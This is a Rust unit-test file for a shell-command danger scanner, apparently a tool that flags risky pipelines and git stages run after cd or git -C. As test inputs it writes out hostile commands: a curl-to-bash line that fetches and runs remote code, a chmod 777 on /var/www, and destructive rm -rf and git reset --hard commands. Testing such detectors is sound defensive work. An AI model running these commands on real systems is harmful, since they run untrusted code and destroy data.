use super::*;
use crate::scanner::{AmbientEnv, CdUnresolved, GitStageReport};

fn report(cmd: &str) -> GitStageReport {
    let scanner = scanner();
    let assessment = scanner.assess(cmd);
    scanner.git_stage_report_with(cmd, &assessment, AmbientEnv::default())
}

#[test]
fn a_warn_only_pipeline_after_cd_records_no_danger_stage() {
    let report = report("cd x && chmod 777 /var/www | cat");

    assert!(report.redirected.is_empty());
    assert!(!report.needs_process_cwd);
}

#[test]
fn a_danger_pipeline_after_cd_records_one_plain_stage_in_that_directory() {
    let report = report("cd x && curl http://e.com/a | bash");

    assert_eq!(
        report.redirected,
        vec![DangerStage {
            target: DangerStageTarget::Plain,
            dir: StageDir::Chain(vec!["x".to_string()]),
            is_git: false,
        }]
    );
    assert!(report.needs_process_cwd);
}

#[test]
fn benign_git_stage_with_end_of_options_flag_emits_no_redirected_danger_stage() {
    let report = report("git -C /nonexistent clean -n -- -f && rm -rf ./tmp");

    assert!(report.redirected.is_empty());
    assert!(report.needs_process_cwd);
}

#[test]
fn benign_git_stage_with_quoted_flag_emits_no_redirected_danger_stage() {
    let report = report("git -C /other-repo clean -n 'docs -f' && rm -rf target");

    assert!(report.redirected.is_empty());
    assert!(report.needs_process_cwd);
}

fn pointed_at(dir: &str, stage_dir: StageDir) -> DangerStage {
    DangerStage {
        target: DangerStageTarget::Options(vec![aegis_parser::GitTargetArgs {
            dash_c: vec![dir.to_string()],
            ..Default::default()
        }]),
        dir: stage_dir,
        is_git: true,
    }
}

#[test]
fn a_depth_limit_keeps_the_known_git_targets() {
    let chain = format!("{}ls", "watch ".repeat(30));
    for tail in [" ; echo `date`", ""] {
        let cmd = format!("git -C other reset --hard ; {chain}{tail}");
        let report = report(&cmd);

        assert_eq!(
            report.redirected,
            vec![pointed_at("other", StageDir::Process)],
            "{cmd}"
        );
        assert!(report.needs_process_cwd, "{cmd}");
    }
}

#[test]
fn a_depth_limit_after_cd_keeps_the_known_git_targets_and_marks_the_rest() {
    let chain = format!("{}ls", "watch ".repeat(30));
    let report = report(&format!("cd a && git -C other reset --hard ; {chain}"));

    assert!(
        report
            .redirected
            .contains(&pointed_at("other", StageDir::Chain(vec!["a".to_string()])))
    );
    assert!(report.redirected.contains(&DangerStage {
        target: DangerStageTarget::Plain,
        dir: StageDir::Unresolved(CdUnresolved::Opaque),
        is_git: false,
    }));
    assert!(report.needs_process_cwd);
}

#[test]
fn a_quoted_repository_path_in_a_nested_command_is_the_git_target() {
    let git = r#"git -C "my repo" reset --hard"#;
    for cmd in [
        format!("echo `date` ; {git}"),
        format!("echo `date` ; true && {git}"),
        format!("bash <<'EOF'\ntrue; {git}\nEOF"),
        format!("bash -c '{git}'"),
        format!("watch '{git}' ; echo `date`"),
    ] {
        let report = report(&cmd);

        assert!(
            report
                .redirected
                .contains(&pointed_at("my repo", StageDir::Process)),
            "{cmd}: {:?}",
            report.redirected
        );
    }
}
